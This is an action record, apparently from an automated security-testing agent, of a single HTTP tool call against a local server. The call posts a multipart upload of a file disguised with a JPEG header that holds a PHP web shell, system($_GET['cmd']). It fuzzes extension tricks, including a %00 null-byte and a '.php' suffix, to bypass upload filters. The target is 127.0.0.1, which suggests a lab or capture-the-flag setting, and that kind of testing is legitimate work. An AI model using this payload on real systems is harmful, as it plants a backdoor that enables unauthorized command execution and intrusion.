# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"--BOUND\r\nContent-Disposition: form-data; name=\"userfile\"; filename=\"pwn.php.{{params(x)}}\"\r\nContent-Type: image/jpeg\r\n\r\nÿØÿà JFIF\r\n\u003c?php system($_GET[\"cmd\"]); ?\u003e\r\n--BOUND--\r\n","concurrent":4,"content-type":"multipart/form-data; boundary=BOUND","fuzztag":true,"keyword":"successfully","max-requests":4,"method":"POST","url":"http://127.0.0.1:32863/index.php","variables":{"x":["jpg","jpg%00","jpg\\u0000.php"]}},"identifier":"upload_php_dot_variants"}
```

